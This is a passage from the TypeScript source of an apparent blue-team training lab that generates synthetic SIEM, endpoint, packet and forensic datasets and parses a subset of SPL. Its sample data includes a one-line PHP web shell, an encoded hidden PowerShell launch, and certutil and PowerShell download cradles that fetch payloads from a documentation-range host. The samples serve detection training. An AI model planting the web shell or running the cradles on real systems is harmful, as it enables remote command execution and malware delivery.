// ============================================================
// Academy Labs — in-browser VM-like execution engine.
//
// Honest simulation: every dataset below is synthetic training
// data generated for BlueTeamDeck. Nothing here connects to a
// real Splunk, Sentinel, Wireshark host, endpoint or network.
// The engines implement the documented *subset* of each query
// language that the labs teach, and they really execute: the
// same pure functions run in the browser for instant feedback
// and on the server for grading, so a client cannot fake a
// result the server would not reproduce.
//
// Supported subsets
//   SPL    index=/sourcetype= terms, field=value / != / > / <,
//          "*wild*" values, NOT terms, | stats count/sum/avg/
//          min/max/dc [as x] by f, | where (and/or), | eval,
//          | fields, | search, | sort [-]f, | head/tail n,
//          | dedup f, | rename, | table a,b
//   KQL    Table | where f ==/!= (case-SENSITIVE, as in real
//          KQL; =~ is the insensitive form) / contains /
//          startswith / endswith (insensitive; *_cs sensitive)
//          (and/or), | summarize count() by f, | sort by f
//          [desc], | take n, | project a,b, | distinct f,
//          | count. Table names are real Sentinel/Defender
//          tables where one exists (SigninLogs, SecurityEvent,
//          DeviceProcessEvents, EmailEvents, AzureActivity,
//          OfficeActivity, AADUserRiskEvents) and honest
//          Sentinel custom-log names (*_CL) where none does.
//   tshark display filters: field ==/!=/>/</>=/<=/contains,
//          && || ! and parentheses over packet fields
//   Sigma  title/logsource/detection selection(+filter) maps
//          at any consistent YAML indentation (standard
//          2-space included), |contains |endswith |startswith
//          (|all) modifiers, list/inline-list values,
//          condition: selection [and not filter]
//   YARA   rule name, $id = "text" [nocase] [wide|ascii]
//          (wide = UTF-16LE, ascii = plain bytes; both
//          together = either), $id = { hex },
//          condition: any|all|N of them, $a and/or $b, not $a
//   Shell  ls cd pwd cat grep head tail wc find sha256sum
//          whoami hostname history echo clear help over a
//          per-lab virtual filesystem
// ============================================================

import { ENTERPRISE_DATASETS, ENTERPRISE_VM_FILES, transpileSigma } from './engine-enterprise'

export type LabRow = Record<string, string | number>
export type LabTool = 'terminal' | 'spl' | 'kql' | 'pcap' | 'sigma' | 'yara' | 'dfir'

export interface LabDataset {
  id: string
  label: string
  /** canonical table/index name learners address in SPL/KQL */
  table: string
  /** legacy/short names still accepted as the KQL table (and SPL index) */
  aliases?: string[]
  /** honest schema note: real Sentinel/Defender table or custom *_CL log */
  schemaNote?: string
  rows: LabRow[]
}

export interface RunResult {
  ok: boolean
  error?: string
  columns: string[]
  rows: LabRow[]
  /** human summary, e.g. "12 events" */
  summary: string
}

const fail = (error: string): RunResult => ({ ok: false, error, columns: [], rows: [], summary: error })
const ok = (rows: LabRow[], noun = 'events'): RunResult => ({
  ok: true,
  columns: rows.length ? Object.keys(rows[0]) : [],
  rows,
  summary: `${rows.length} ${noun}`,
})

// ------------------------------------------------------------------
// Synthetic datasets (SIMULATED — invented hosts, users, addresses)
// ------------------------------------------------------------------

function authRows(): LabRow[] {
  const rows: LabRow[] = []
  const users = ['a.rahman', 'j.okafor', 'm.petrova', 's.nguyen', 't.haddad']
  const hosts = ['WS-FIN-014', 'WS-HR-022', 'WS-ENG-031', 'WS-OPS-007']
  let minute = 0
  const stamp = () => `2027-01-02T0${8 + Math.floor(minute / 60)}:${String(minute % 60).padStart(2, '0')}:00Z`
  for (let i = 0; i < 40; i++) {
    minute += 3
    rows.push({
      _time: stamp(), index: 'auth', sourcetype: 'wineventlog:security',
      user: users[i % users.length], src_ip: `10.20.${4 + (i % 6)}.${30 + i}`,
      host: hosts[i % hosts.length], action: i % 9 === 4 ? 'failure' : 'success',
      EventCode: i % 9 === 4 ? 4625 : 4624, logon_type: 2,
    })
  }
  // Password-spray burst against one account from one external source.
  for (let i = 0; i < 18; i++) {
    minute += 1
    rows.push({
      _time: stamp(), index: 'auth', sourcetype: 'wineventlog:security',
      user: 'svc.backup', src_ip: '203.0.113.77', host: 'VPN-GW-01',
      action: i === 17 ? 'success' : 'failure', EventCode: i === 17 ? 4624 : 4625, logon_type: 10,
    })
  }
  return rows
}

function proxyRows(): LabRow[] {
  const rows: LabRow[] = []
  const domains = ['updates.example.net', 'docs.example.org', 'cdn.example.com', 'mail.example.org']
  for (let i = 0; i < 36; i++) {
    rows.push({
      _time: `2027-01-02T09:${String(i).padStart(2, '0')}:00Z`, index: 'proxy', sourcetype: 'proxy:access',
      user: ['a.rahman', 'j.okafor', 'm.petrova'][i % 3], dest_host: domains[i % domains.length],
      bytes_out: 800 + ((i * 137) % 4000), method: 'GET', status: 200,
    })
  }
  for (let i = 0; i < 9; i++) {
    rows.push({
      _time: `2027-01-02T09:${40 + i}:00Z`, index: 'proxy', sourcetype: 'proxy:access',
      user: 's.nguyen', dest_host: 'pastebin-mirror.example.net',
      bytes_out: 420000 + i * 31000, method: 'POST', status: 200,
    })
  }
  return rows
}

function signinRows(): LabRow[] {
  const rows: LabRow[] = []
  const base: Array<[string, string, string]> = [
    ['a.rahman@example.com', 'IN', '203.0.113.10'],
    ['j.okafor@example.com', 'GB', '198.51.100.24'],
    ['m.petrova@example.com', 'DE', '192.0.2.55'],
    ['t.haddad@example.com', 'AE', '198.51.100.90'],
  ]
  for (let i = 0; i < 28; i++) {
    const [upn, country, ip] = base[i % base.length]
    rows.push({
      TimeGenerated: `2027-01-02T0${7 + Math.floor(i / 10)}:${String((i * 7) % 60).padStart(2, '0')}:00Z`,
      UserPrincipalName: upn, IPAddress: ip, Location: country,
      ResultType: i % 8 === 5 ? 50126 : 0, RiskLevelDuringSignIn: 'none', AppDisplayName: 'Microsoft 365',
    })
  }
  rows.push(
    { TimeGenerated: '2027-01-02T08:12:00Z', UserPrincipalName: 'm.petrova@example.com', IPAddress: '203.0.113.201', Location: 'BR', ResultType: 0, RiskLevelDuringSignIn: 'high', AppDisplayName: 'Microsoft 365' },
    { TimeGenerated: '2027-01-02T08:19:00Z', UserPrincipalName: 'm.petrova@example.com', IPAddress: '203.0.113.201', Location: 'BR', ResultType: 0, RiskLevelDuringSignIn: 'high', AppDisplayName: 'Exchange Online' },
  )
  return rows
}

function processRows(): LabRow[] {
  // Real Defender for Endpoint DeviceProcessEvents schema (subset):
  // FolderPath/InitiatingProcessFolderPath carry the full image path,
  // FileName/InitiatingProcessFileName the leaf name.
  const leaf = (path: string) => path.split('\\').pop() ?? path
  const mk = (t: string, host: string, user: string, image: string, parent: string, cmd: string, pid: number): LabRow => ({
    Timestamp: t, DeviceName: host, AccountName: user,
    FileName: leaf(image), FolderPath: image,
    InitiatingProcessFileName: leaf(parent), InitiatingProcessFolderPath: parent,
    ProcessCommandLine: cmd, ProcessId: pid,
  })
  return [
    mk('2027-01-02T09:01:00Z', 'WS-FIN-014', 'a.rahman', 'C:\\Windows\\explorer.exe', 'C:\\Windows\\System32\\userinit.exe', 'explorer.exe', 4100),
    mk('2027-01-02T09:02:00Z', 'WS-FIN-014', 'a.rahman', 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', 'C:\\Windows\\explorer.exe', 'WINWORD.EXE /n invoice.docm', 5120),
    mk('2027-01-02T09:03:00Z', 'WS-FIN-014', 'a.rahman', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', 'powershell.exe -nop -w hidden -enc aQBmACAAKABpAHcAcgAgAC0AdQBzAGUA', 6124),
    mk('2027-01-02T09:04:00Z', 'WS-FIN-014', 'a.rahman', 'C:\\Windows\\System32\\rundll32.exe', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'rundll32.exe C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll,Start', 6201),
    mk('2027-01-02T09:05:00Z', 'WS-ENG-031', 's.nguyen', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'C:\\Windows\\explorer.exe', 'powershell.exe -File C:\\Scripts\\build.ps1', 7300),
    mk('2027-01-02T09:06:00Z', 'WS-ENG-031', 's.nguyen', 'C:\\Windows\\System32\\cmd.exe', 'C:\\Windows\\explorer.exe', 'cmd.exe /c ipconfig', 7312),
    mk('2027-01-02T09:07:00Z', 'SRV-DB-02', 'svc.backup', 'C:\\Windows\\System32\\svchost.exe', 'C:\\Windows\\System32\\services.exe', 'svchost.exe -k netsvcs', 980),
    mk('2027-01-02T09:08:00Z', 'WS-HR-022', 'j.okafor', 'C:\\Windows\\System32\\notepad.exe', 'C:\\Windows\\explorer.exe', 'notepad.exe notes.txt', 4402),
    mk('2027-01-02T09:09:00Z', 'WS-FIN-014', 'a.rahman', 'C:\\Windows\\System32\\certutil.exe', 'C:\\Windows\\System32\\rundll32.exe', 'certutil.exe -urlcache -split -f http://198.51.100.77/payload.bin payload.bin', 6400),
    mk('2027-01-02T09:10:00Z', 'WS-OPS-007', 't.haddad', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'C:\\Windows\\explorer.exe', 'powershell.exe Get-Service', 8100),
  ]
}

function packetRows(): LabRow[] {
  const rows: LabRow[] = []
  let frame = 0
  const push = (r: LabRow) => rows.push({ 'frame.number': ++frame, ...r })
  for (let i = 0; i < 24; i++) {
    push({
      'frame.time': `09:${String(10 + Math.floor(i / 6))}:${String((i * 9) % 60).padStart(2, '0')}`,
      'ip.src': '10.20.4.31', 'ip.dst': '10.20.0.53', 'ip.addr': '10.20.4.31',
      'udp.port': 53, 'tcp.port': 0, 'frame.len': 84 + (i % 5) * 12,
      'dns.qry.name': ['updates.example.net', 'docs.example.org', 'mail.example.org'][i % 3],
      'dns.flags.response': i % 2, 'http.request.method': '', 'http.host': '', _ws_col_Protocol: 'DNS',
      'tls.handshake.extensions_server_name': '',
    })
  }
  // DNS tunnelling: long encoded subdomains, large TXT queries.
  for (let i = 0; i < 10; i++) {
    push({
      'frame.time': `09:15:${String(i * 5).padStart(2, '0')}`,
      'ip.src': '10.20.4.31', 'ip.dst': '198.51.100.53', 'ip.addr': '10.20.4.31',
      'udp.port': 53, 'tcp.port': 0, 'frame.len': 940 + i * 37,
      'dns.qry.name': `aGVsbG8td29ybGQtY2h1bms${i}.tunnel.example.net`,
      'dns.flags.response': 0, 'http.request.method': '', 'http.host': '', _ws_col_Protocol: 'DNS',
      'tls.handshake.extensions_server_name': '',
    })
  }
  for (let i = 0; i < 12; i++) {
    push({
      'frame.time': `09:20:${String(i * 4).padStart(2, '0')}`,
      'ip.src': '10.20.4.44', 'ip.dst': '203.0.113.80', 'ip.addr': '10.20.4.44',
      'udp.port': 0, 'tcp.port': 443, 'frame.len': 320 + (i % 4) * 90,
      'dns.qry.name': '', 'dns.flags.response': 0,
      'http.request.method': '', 'http.host': '', _ws_col_Protocol: 'TLS',
      'tls.handshake.extensions_server_name': 'docs.example.org',
    })
  }
  for (let i = 0; i < 5; i++) {
    push({
      'frame.time': `09:24:${String(i * 7).padStart(2, '0')}`,
      'ip.src': '10.20.4.31', 'ip.dst': '198.51.100.77', 'ip.addr': '10.20.4.31',
      'udp.port': 0, 'tcp.port': 80, 'frame.len': 1500 + i * 400,
      'dns.qry.name': '', 'dns.flags.response': 0,
      'http.request.method': 'POST', 'http.host': '198.51.100.77', _ws_col_Protocol: 'HTTP',
      'tls.handshake.extensions_server_name': '',
    })
  }
  return rows
}

function fileRows(): LabRow[] {
  return [
    { name: 'invoice_viewer.exe', size: 184320, content: 'MZ....This program cannot be run in DOS mode....invoice viewer build 4.2' },
    { name: 'shell.php', size: 2310, content: '<?php if(isset($_REQUEST["cmd"])){ system($_REQUEST["cmd"]); } ?>' },
    { name: 'readme.txt', size: 512, content: 'Quarterly finance export. Handle per retention policy.' },
    { name: 'loader.bin', size: 92160, content: 'MZ....virtualalloc....winexec....http://198.51.100.77/payload.bin....' },
    { name: 'photo.jpg', size: 402112, content: 'JFIF....Exif....Canon....' },
    { name: 'update.ps1', size: 4096, content: 'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://198.51.100.77/a")' },
  ]
}

function dfirRows(): LabRow[] {
  return [
    { artifact: 'Prefetch', path: 'C:\\Windows\\Prefetch\\POWERSHELL.EXE-1A2B3C.pf', detail: 'Last run 2027-01-02 09:03, run count 3', user: 'a.rahman' },
    { artifact: 'Prefetch', path: 'C:\\Windows\\Prefetch\\CERTUTIL.EXE-9F8E7D.pf', detail: 'Last run 2027-01-02 09:09, run count 1', user: 'a.rahman' },
    { artifact: 'RunKey', path: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater', detail: 'rundll32.exe C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll,Start', user: 'a.rahman' },
    { artifact: 'ScheduledTask', path: '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag', detail: 'Legitimate weekly defrag task', user: 'SYSTEM' },
    { artifact: 'BrowserHistory', path: 'https://docs.example.org/policy', detail: 'Visited 2027-01-02 08:40', user: 'a.rahman' },
    { artifact: 'BrowserDownload', path: 'C:\\Users\\a.rahman\\Downloads\\invoice.docm', detail: 'Downloaded 2027-01-02 09:01 from http://198.51.100.77/invoice.docm', user: 'a.rahman' },
    { artifact: 'ShimCache', path: 'C:\\Users\\a.rahman\\AppData\\Local\\Temp\\upd.dll', detail: 'Last modified 2027-01-02 09:04, executed flag set', user: 'a.rahman' },
    { artifact: 'AmCache', path: 'C:\\Users\\a.rahman\\Downloads\\invoice.docm', detail: 'SHA1 recorded, first seen 2027-01-02 09:01', user: 'a.rahman' },
    { artifact: 'USBHistory', path: 'USBSTOR\\Disk&Ven_SanDisk', detail: 'First connected 2026-12-18', user: 'j.okafor' },
    { artifact: 'LNK', path: 'C:\\Users\\a.rahman\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\invoice.lnk', detail: 'Target C:\\Users\\a.rahman\\Downloads\\invoice.docm', user: 'a.rahman' },
  ]
}


function emailRows(): LabRow[] {
  const rows: LabRow[] = []
  for (let i = 0; i < 18; i++) {
    rows.push({
      _time: `2027-01-02T07:${String(i * 2).padStart(2, '0')}:00Z`, index: 'email', sourcetype: 'email:gateway',
      user: ['j.okafor', 't.haddad', 's.nguyen'][i % 3], sender: 'news@docs.example.org',
      sender_domain: 'docs.example.org', subject: 'Weekly policy digest', auth_dmarc: 'pass',
      attachment: 'none', url_domain: 'docs.example.org', action: 'delivered',
    })
  }
  const targets: Array<[string, string]> = [
    ['a.rahman', 'clicked'], ['m.petrova', 'clicked'], ['j.okafor', 'reported'],
    ['s.nguyen', 'delivered'], ['t.haddad', 'reported'], ['k.diallo', 'delivered'],
  ]
  targets.forEach(([user, action], i) => rows.push({
    _time: `2027-01-02T08:0${i}:00Z`, index: 'email', sourcetype: 'email:gateway',
    user, sender: 'payroll@payroll-verify.example', sender_domain: 'payroll-verify.example',
    subject: 'Urgent: verify payroll bank details', auth_dmarc: 'pass-lookalike',
    attachment: 'none', url_domain: 'payroll-verify.example', action,
  }))
  return rows
}

function vulnRows(): LabRow[] {
  const mk = (host: string, cve: string, cvss: number, epss: number, kev: string, exposure: string, criticality: string, age: number, service: string): LabRow => ({
    _time: '2027-01-02T06:00:00Z', index: 'vuln', sourcetype: 'vuln:scan',
    host, cve, cvss, epss, kev, exposure, asset_criticality: criticality, patch_age_days: age, service,
  })
  return [
    mk('VPN-GW-01', 'CVE-2027-1001', 9.1, 0.92, 'yes', 'internet', 'critical', 21, 'ssl-vpn'),
    mk('WS-FIN-014', 'CVE-2027-1002', 7.5, 0.41, 'no', 'internal', 'high', 9, 'browser'),
    mk('SRV-DB-02', 'CVE-2027-1003', 8.8, 0.63, 'yes', 'internal', 'critical', 14, 'database'),
    mk('WS-HR-022', 'CVE-2027-1004', 5.3, 0.05, 'no', 'internal', 'medium', 30, 'office'),
    mk('MAIL-01', 'CVE-2027-1005', 9.8, 0.88, 'yes', 'internet', 'high', 6, 'smtp'),
    mk('WS-ENG-031', 'CVE-2027-1006', 6.1, 0.12, 'no', 'internal', 'medium', 12, 'ide'),
    mk('BACKUP-01', 'CVE-2027-1007', 7.2, 0.35, 'no', 'internal', 'critical', 18, 'backup-agent'),
    mk('WS-OPS-007', 'CVE-2027-1008', 4.0, 0.02, 'no', 'internal', 'low', 45, 'media-player'),
  ]
}

function cloudRows(): LabRow[] {
  const mk = (t: string, caller: string, op: string, rg: string, ip: string, status = 'Succeeded'): LabRow => ({
    TimeGenerated: t, Caller: caller, OperationName: op, ResourceGroup: rg, CallerIpAddress: ip, ActivityStatus: status,
    SubscriptionId: 'prod-sub-01',
  })
  return [
    mk('2027-01-02T07:10:00Z', 'ops.lead@example.com', 'Microsoft.Compute/virtualMachines/read', 'rg-prod', '10.20.4.10'),
    mk('2027-01-02T07:25:00Z', 'ops.lead@example.com', 'Microsoft.Storage/storageAccounts/read', 'rg-prod', '10.20.4.10'),
    mk('2027-01-02T08:31:00Z', 'cloud.admin@example.com', 'Microsoft.Authorization/roleAssignments/write', 'rg-prod', '203.0.113.201'),
    mk('2027-01-02T08:34:00Z', 'cloud.admin@example.com', 'Microsoft.Storage/storageAccounts/listKeys/action', 'rg-data', '203.0.113.201'),
    mk('2027-01-02T08:37:00Z', 'cloud.admin@example.com', 'Microsoft.Network/networkSecurityGroups/securityRules/write', 'rg-prod', '203.0.113.201'),
    mk('2027-01-02T08:39:00Z', 'cloud.admin@example.com', 'Microsoft.Insights/diagnosticSettings/delete', 'rg-prod', '203.0.113.201'),
    mk('2027-01-02T08:52:00Z', 'svc-deploy@example.com', 'Microsoft.ContainerService/managedClusters/read', 'rg-prod', '10.20.4.20'),
    mk('2027-01-02T09:05:00Z', 'ops.lead@example.com', 'Microsoft.KeyVault/vaults/read', 'rg-prod', '10.20.4.10'),
  ]
}

function mailboxRows(): LabRow[] {
  const mk = (t: string, user: string, op: string, ip: string, params: string): LabRow => ({
    TimeGenerated: t, UserId: user, Operation: op, Workload: 'Exchange', ClientIP: ip, ResultStatus: 'Succeeded', Parameters: params,
  })
  return [
    mk('2027-01-02T08:15:00Z', 'j.okafor@example.com', 'MailItemsAccessed', '10.20.5.44', 'folder=Inbox'),
    mk('2027-01-02T08:26:00Z', 'm.petrova@example.com', 'New-InboxRule', '203.0.113.201', 'rule=RSS forwardTo=collector@external.example deleteAfterForward=true'),
    mk('2027-01-02T08:27:00Z', 'm.petrova@example.com', 'Set-Mailbox', '203.0.113.201', 'forwardingSmtpAddress=collector@external.example'),
    mk('2027-01-02T08:40:00Z', 'a.rahman@example.com', 'Send', '10.20.4.31', 'subject=Invoice query'),
    mk('2027-01-02T09:02:00Z', 's.nguyen@example.com', 'MailItemsAccessed', '10.20.4.60', 'folder=SentItems'),
  ]
}

function identityRows(): LabRow[] {
  const mk = (t: string, upn: string, type: string, level: string, ip: string, country: string): LabRow => ({
    TimeGenerated: t, UserPrincipalName: upn, RiskEventType: type, RiskLevel: level,
    IpAddress: ip, Location: country, DetectionTimingType: 'realtime',
  })
  return [
    mk('2027-01-02T07:50:00Z', 'j.okafor@example.com', 'unfamiliarFeatures', 'low', '198.51.100.24', 'GB'),
    mk('2027-01-02T08:12:00Z', 'm.petrova@example.com', 'anonymizedIPAddress', 'high', '203.0.113.201', 'BR'),
    mk('2027-01-02T08:13:00Z', 'm.petrova@example.com', 'unfamiliarFeatures', 'high', '203.0.113.201', 'BR'),
    mk('2027-01-02T08:20:00Z', 'm.petrova@example.com', 'tokenIssuerAnomaly', 'medium', '203.0.113.201', 'BR'),
    mk('2027-01-02T09:10:00Z', 't.haddad@example.com', 'unfamiliarFeatures', 'low', '198.51.100.90', 'AE'),
  ]
}

function flowRows(): LabRow[] {
  const rows: LabRow[] = []
  for (let i = 0; i < 16; i++) {
    rows.push({
      _time: `2027-01-02T09:${String(i * 3).padStart(2, '0')}:00Z`, index: 'flow', sourcetype: 'flow:netflow',
      src_ip: '10.20.4.44', dst_ip: '203.0.113.80', dst_port: 443,
      bytes_out: 4000 + ((i * 977) % 9000), bytes_in: 30000 + ((i * 331) % 20000),
      packets: 40 + (i % 9), duration_sec: 12 + (i % 20), app: 'https',
    })
  }
  // Beacon: small, regular, single destination.
  for (let i = 0; i < 12; i++) {
    rows.push({
      _time: `2027-01-02T09:${String(i * 5).padStart(2, '0')}:00Z`, index: 'flow', sourcetype: 'flow:netflow',
      src_ip: '10.20.4.31', dst_ip: '198.51.100.77', dst_port: 443,
      bytes_out: 380 + (i % 3) * 12, bytes_in: 512, packets: 6, duration_sec: 2, app: 'https',
    })
  }
  rows.push(
    { _time: '2027-01-02T09:40:00Z', index: 'flow', sourcetype: 'flow:netflow', src_ip: '10.20.4.60', dst_ip: '203.0.113.90', dst_port: 443, bytes_out: 8400000, bytes_in: 120000, packets: 6200, duration_sec: 540, app: 'https-backup' },
    { _time: '2027-01-02T09:45:00Z', index: 'flow', sourcetype: 'flow:netflow', src_ip: '10.20.4.60', dst_ip: '203.0.113.90', dst_port: 443, bytes_out: 7900000, bytes_in: 110000, packets: 5900, duration_sec: 510, app: 'https-backup' },
    { _time: '2027-01-02T09:50:00Z', index: 'flow', sourcetype: 'flow:netflow', src_ip: '10.20.4.31', dst_ip: '198.51.100.53', dst_port: 53, bytes_out: 94000, bytes_in: 21000, packets: 220, duration_sec: 300, app: 'dns-external' },
  )
  return rows
}

function ctiRows(): LabRow[] {
  const mk = (indicator: string, type: string, confidence: number, first: string, last: string, source: string, tlp: string, expires: number): LabRow => ({
    _time: '2027-01-02T06:30:00Z', index: 'cti', sourcetype: 'cti:feed',
    indicator, type, confidence, first_seen: first, last_seen: last, source, tlp, expires_days: expires,
  })
  return [
    mk('198.51.100.77', 'ip', 92, '2027-01-01', '2027-01-02', 'internal-case', 'TLP:AMBER', 12),
    mk('tunnel.example.net', 'domain', 90, '2027-01-01', '2027-01-02', 'internal-case', 'TLP:AMBER', 28),
    mk('payroll-verify.example', 'domain', 85, '2027-01-02', '2027-01-02', 'email-gateway', 'TLP:GREEN', 30),
    mk('203.0.113.201', 'ip', 88, '2027-01-02', '2027-01-02', 'identity-risk', 'TLP:AMBER', 10),
    mk('192.0.2.200', 'ip', 40, '2026-11-01', '2026-11-20', 'partner-feed', 'TLP:GREEN', -25),
    mk('old-c2.example.net', 'domain', 55, '2026-10-01', '2026-11-01', 'partner-feed', 'TLP:GREEN', -40),
    mk('9f2ca41b0000000000000000000000000000000000000000000000000000beef', 'hash', 95, '2027-01-01', '2027-01-02', 'malware-lab', 'TLP:AMBER', 365),
    mk('198.51.100.99', 'ip', 30, '2026-12-01', '2026-12-05', 'partner-feed', 'TLP:CLEAR', -10),
  ]
}

export const LAB_DATASETS: Record<string, LabDataset> = {
  auth: { id: 'auth', label: 'Authentication events (simulated)', table: 'auth', rows: authRows() },
  proxy: { id: 'proxy', label: 'Web proxy access (simulated)', table: 'proxy', rows: proxyRows() },
  signin: { id: 'signin', label: 'Entra sign-in logs (simulated)', table: 'SigninLogs', schemaNote: 'Real Sentinel table: SigninLogs.', rows: signinRows() },
  process: { id: 'process', label: 'Defender endpoint process events (simulated)', table: 'DeviceProcessEvents', schemaNote: 'Real Defender XDR table: DeviceProcessEvents (FolderPath = full image path).', rows: processRows() },
  packets: { id: 'packets', label: 'Packet capture summary (simulated)', table: 'packets', rows: packetRows() },
  files: { id: 'files', label: 'Recovered files for content rules (simulated)', table: 'files', rows: fileRows() },
  dfir: { id: 'dfir', label: 'DFIR artifact collection (simulated)', table: 'artifacts', rows: dfirRows() },
  email: { id: 'email', label: 'Email gateway events (simulated)', table: 'email', rows: emailRows() },
  vuln: { id: 'vuln', label: 'Vulnerability scan findings (simulated)', table: 'vuln', rows: vulnRows() },
  cloud: { id: 'cloud', label: 'Azure control-plane audit (simulated)', table: 'AzureActivity', schemaNote: 'Real Sentinel table: AzureActivity.', rows: cloudRows() },
  mailbox: { id: 'mailbox', label: 'Microsoft 365 mailbox audit (simulated)', table: 'OfficeActivity', schemaNote: 'Real Sentinel table: OfficeActivity.', rows: mailboxRows() },
  identity: { id: 'identity', label: 'Entra ID Protection risk detections (simulated)', table: 'AADUserRiskEvents', aliases: ['IdentityRiskEvents'], schemaNote: 'Real Sentinel table: AADUserRiskEvents (Entra ID Protection).', rows: identityRows() },
  flow: { id: 'flow', label: 'Network flow records (simulated)', table: 'flow', rows: flowRows() },
  cti: { id: 'cti', label: 'Threat-intel indicator feed (simulated)', table: 'cti', rows: ctiRows() },
  ...ENTERPRISE_DATASETS,
}

// ------------------------------------------------------------------
// Shared helpers
// ------------------------------------------------------------------

const stripQuotes = (s: string) => s.trim().replace(/^"(.*)"$/, '$1').replace(/^'(.*)'$/, '$1')

function compare(cell: string | number | undefined, op: string, raw: string, caseSensitive = false): boolean {
  const value = stripQuotes(raw)
  const cellStr = String(cell ?? '')
  const fold = (x: string) => (caseSensitive ? x : x.toLowerCase())
  if (op === 'contains') return fold(cellStr).includes(fold(value))
  if (op === 'startswith') return fold(cellStr).startsWith(fold(value))
  if (op === 'endswith') return fold(cellStr).endsWith(fold(value))
  const cellNum = Number(cell)
  const valNum = Number(value)
  const numeric = cell !== undefined && cellStr.trim() !== '' && !Number.isNaN(cellNum) && value.trim() !== '' && !Number.isNaN(valNum)
  switch (op) {
    case '==': case '=': {
      if (value.includes('*')) {
        const rx = new RegExp('^' + value.split('*').map((p) => p.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).join('.*') + '$', caseSensitive ? '' : 'i')
        return rx.test(cellStr)
      }
      // KQL == is case-sensitive (real KQL); SPL/Sigma/tshark callers
      // pass caseSensitive=false except tshark string equality.
      return numeric ? cellNum === valNum : fold(cellStr) === fold(value)
    }
    case '!=': case '<>': return !compare(cell, '==', raw, caseSensitive)
    case '>': return numeric ? cellNum > valNum : cellStr > value
    case '<': return numeric ? cellNum < valNum : cellStr < value
    case '>=': return numeric ? cellNum >= valNum : cellStr >= value
    case '<=': return numeric ? cellNum <= valNum : cellStr <= value
    default: return false
  }
}

function splitPipeline(q: string): string[] {
  const parts: string[] = []
  let cur = ''
  let inQ = false
  for (const ch of q) {
    if (ch === '"') inQ = !inQ
    if (ch === '|' && !inQ) { parts.push(cur.trim()); cur = '' } else cur += ch
  }
  if (cur.trim()) parts.push(cur.trim())
  return parts
}

function statsBy(rows: LabRow[], field: string): LabRow[] {
  const counts = new Map<string, number>()
  for (const r of rows) counts.set(String(r[field] ?? ''), (counts.get(String(r[field] ?? '')) ?? 0) + 1)
  return [...counts.entries()].map(([k, count]) => ({ [field]: k, count }))
}

// ------------------------------------------------------------------
// SPL subset (beyond stats: eval, fields, search, compound where,
// sum/avg/min/max/dc aggregations, NOT terms)
// ------------------------------------------------------------------

function splTermFilter(rows: LabRow[], term: string, dataset: LabDataset): LabRow[] | string {
  const negated = /^NOT$/i.test(term)
  if (negated) return rows
  const m = /^([\w.]+)\s*(>=|<=|!=|=|>|<)\s*(.+)$/.exec(term)
  if (m) {
    const [, field, op, value] = m
    if (field === 'index') {
      const want = stripQuotes(value)
      if (op === '=' || op === '==') {
        const names = [dataset.table, ...(dataset.aliases ?? []), dataset.id]
        if (want !== '*' && !names.includes(want)) {
          return `index=${want} has no events in this lab VM. This dataset is index=${dataset.id} (table ${dataset.table}).`
        }
        return rows
      }
      return rows.filter((r) => compare(r.index ?? dataset.id, op, value))
    }
    if (field === 'sourcetype') return rows.filter((r) => compare(r.sourcetype ?? '', op, value))
    return rows.filter((r) => compare(r[field], op, value))
  }
  const needle = stripQuotes(term).toLowerCase()
  return rows.filter((r) => Object.values(r).some((v) => String(v).toLowerCase().includes(needle)))
}

function splWhere(rows: LabRow[], expr: string): LabRow[] | string {
  // Compound where: cond (AND|OR cond)* — AND binds tighter.
  const orGroups = expr.split(/\s+OR\s+/i)
  const testOne = (r: LabRow, cond: string): boolean | string => {
    const m = /^([\w.]+)\s*(>=|<=|!=|==|=|>|<)\s*(.+)$/.exec(cond.trim())
    if (!m) return `Unsupported where condition: "${cond.trim()}". Use field=value, field!=value, field>number, joined by AND/OR.`
    return compare(r[m[1]], m[2] === '==' ? '=' : m[2], m[3])
  }
  const out: LabRow[] = []
  for (const r of rows) {
    let matched = false
    for (const group of orGroups) {
      let groupOk = true
      for (const cond of group.split(/\s+AND\s+/i)) {
        const v = testOne(r, cond)
        if (typeof v === 'string') return v
        if (!v) groupOk = false
      }
      if (groupOk) matched = true
    }
    if (matched) out.push(r)
  }
  return out
}

/** Safe arithmetic eval: numbers, field refs, + - * / % and parens. No dynamic code execution. */
function splEvalExpr(row: LabRow, expr: string): number | string {
  const tokens = expr.match(/"[^"]*"|'[^']*'|\d+(?:\.\d+)?|[\w.]+|[()+\-*/%]/g) ?? []
  if (!tokens.length || tokens.join('').replace(/\s/g, '') !== expr.replace(/\s/g, '')) {
    return `Unsupported eval expression: "${expr}". Use numbers, fields, + - * / % and parentheses, or a quoted string.`
  }
  let pos = 0
  const peek = () => tokens[pos]
  function parseSum(): number | string {
    let left = parseProduct()
    while (peek() === '+' || peek() === '-') {
      const op = tokens[pos++]
      const right = parseProduct()
      if (typeof left === 'string' || typeof right === 'string') return 'eval operands must be numeric (quote a literal string instead).'
      left = op === '+' ? left + right : left - right
    }
    return left
  }
  function parseProduct(): number | string {
    let left = parseAtom()
    while (peek() === '*' || peek() === '/' || peek() === '%') {
      const op = tokens[pos++]
      const right = parseAtom()
      if (typeof left === 'string' || typeof right === 'string') return 'eval operands must be numeric.'
      if ((op === '/' || op === '%') && right === 0) return 'eval division by zero.'
      left = op === '*' ? left * right : op === '/' ? left / right : left % right
    }
    return left
  }
  function parseAtom(): number | string {
    const t = tokens[pos++]
    if (t === undefined) return 'Unexpected end of eval expression.'
    if (t === '(') { const v = parseSum(); if (tokens[pos++] !== ')') return 'Missing ) in eval expression.'; return v }
    if (t === '-') { const v = parseAtom(); return typeof v === 'number' ? -v : v }
    if (/^["']/.test(t)) return stripQuotes(t)
    if (/^\d/.test(t)) return Number(t)
    const cell = row[t]
    if (cell === undefined) return `eval field "${t}" is not in this dataset.`
    const n = Number(cell)
